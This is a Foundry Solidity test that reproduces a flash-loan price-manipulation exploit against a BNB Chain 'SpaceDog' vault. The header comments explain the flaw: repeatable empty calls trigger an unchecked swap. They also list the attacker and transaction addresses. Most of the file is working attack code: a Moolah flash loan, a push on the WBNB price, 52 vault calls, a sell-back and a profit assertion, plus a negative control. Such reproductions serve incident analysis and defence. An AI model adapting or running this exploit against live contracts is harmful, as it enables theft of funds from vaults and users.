// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// SpaceDog vault re-executes the same pending order on every empty call (BNB Chain, 2026-12-10)
//
// Offline, cheat-OK reproduction of the realized loss. Forks BNB Chain one block before the attack
// tx and replays it against the real verified contracts (PancakeSwap V3 router, USDT/WBNB and
// SPCXB/USDT pools, Lista Moolah). No mocks, no vm.store, no vm.prank of a protocol identity.
//
// @Incident
// The SpaceDog vault (BeaconProxy, implementation unverified) holds the SPCXB of the SpaceDog meme
// token and carries a standing order to swap one SPCXB (minimum out 2 wei). Calling the vault with
// empty calldata — anyone can — makes it swap 1 SPCXB through the PancakeSwap V3 router along
// SPCXB -> USDT -> WBNB (0.25% pools). The order is read again, not consumed, so the call can be
// repeated until the vault's SPCXB runs out, and the 2-wei minimum out leaves the price unchecked.
//   Attacker EOA      : https://bscscan.com/address/0xa56405ed3aa2ff76b93d9ffcffec530d9aea4896
//   Attack contract   : https://bscscan.com/address/0x5d68157b791662c2361cc88a2d2b1cfd06f9d122
//   Vulnerable vault  : https://bscscan.com/address/0xcc1e0d026fbdd2aead60b7ac0a89253251285ccf
//   Attack tx         : https://bscscan.com/tx/0x9b422767311cd725091b7c28ff4acc1c7429737b09824315588be1e40c582061
//
// @Attack
// The attacker flash-borrows 200,000 USDT from Lista Moolah and buys WBNB in the USDT/WBNB 0.25%
// pool first, pushing WBNB's price up. Every subsequent empty call makes the vault sell 1 SPCXB for
// USDT and buy WBNB with it, at the pushed price, so the vault receives only a few wei of WBNB and
// the USDT it produced stays in the pool. After 52 calls the attacker sells the WBNB back, takes the
// USDT the vault's swaps left in the pool, and repays the loan. Profit equals the attack tx to the wei.
//
// @Result
// Attacker keeps 6,480.593007692511973223 USDT; the vault loses 52 SPCXB. The negative control runs
// the same 52 empty calls with no price manipulation around them and shows a passive caller gains nothing.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata) external payable returns (uint256);
}

contract SpaceDog_exp is Test {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant SPCXB = IERC20(0xbe9D156892E55e7154BcD3cB0FEA677F9D3103E1);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    ISwapRouter constant ROUTER = ISwapRouter(0x1b81D678ffb9C0263b24A97847620C99d213eB14);
    address constant VAULT = 0xCC1e0d026fBdd2AEaD60b7aC0A89253251285CCf;

    uint256 constant LOAN = 200_000 ether;
    uint256 constant CALLS = 52;

    function setUp() public {
        // The attack is transaction 2 of its block; the two before it leave the result unchanged
        // (checked: same profit as a fork at the transaction).
        vm.createSelectFork("http://127.0.0.1:8546", 138_485_456);
        vm.label(address(USDT), "USDT");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(SPCXB), "SPCXB");
        vm.label(VAULT, "SpaceDog vault");
        vm.label(address(MOOLAH), "Moolah");
        vm.label(address(ROUTER), "PancakeSwap V3 SwapRouter");
    }

    function testExploit() public {
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 vaultSpcxb = SPCXB.balanceOf(VAULT);

        USDT.approve(address(MOOLAH), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), LOAN, "");

        uint256 profit = USDT.balanceOf(address(this)) - usdtBefore;
        emit log_named_decimal_uint("attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vault SPCXB lost", vaultSpcxb - SPCXB.balanceOf(VAULT), 18);
        assertEq(vaultSpcxb - SPCXB.balanceOf(VAULT), CALLS * 1 ether);
        assertEq(profit, 6_480_593_007_692_511_973_223);
    }

    // Negative control: the SAME entry (empty calls that trigger the vault's pending order) 52 times,
    // but with no flash-loan price manipulation wrapped around it. The vault still swaps its SPCXB at
    // the fair pool price, but a passive caller receives nothing — the profit lives entirely in the
    // price sandwich, not in the repeatable call.
    function testControl_EmptyCallsNoProfit() public {
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 wbnbBefore = WBNB.balanceOf(address(this));

        for (uint256 i = 0; i < CALLS; i++) {
            (bool ok,) = VAULT.call("");
            require(ok, "vault call failed");
        }

        emit log_named_decimal_uint("caller USDT gain", USDT.balanceOf(address(this)) - usdtBefore, 18);
        emit log_named_decimal_uint("caller WBNB gain", WBNB.balanceOf(address(this)) - wbnbBefore, 18);
        assertEq(USDT.balanceOf(address(this)), usdtBefore, "caller must not gain USDT");
        assertEq(WBNB.balanceOf(address(this)), wbnbBefore, "caller must not gain WBNB");
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        USDT.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);

        // 1. Push the WBNB price up in the USDT/WBNB 0.25% pool.
        swap(address(USDT), address(WBNB), LOAN);

        // 2. Each empty call makes the vault sell 1 SPCXB for USDT and buy WBNB with it, at the pushed price.
        for (uint256 i = 0; i < CALLS; i++) {
            (bool ok,) = VAULT.call("");
            require(ok, "vault call failed");
        }

        // 3. Sell the WBNB back; the pool pays out the USDT the vault's swaps left in it.
        swap(address(WBNB), address(USDT), WBNB.balanceOf(address(this)));
    }

    function swap(address from, address to, uint256 amount) internal {
        ROUTER.exactInputSingle(ISwapRouter.ExactInputSingleParams(from, to, 2500, address(this), block.timestamp, amount, 0, 0));
    }
}
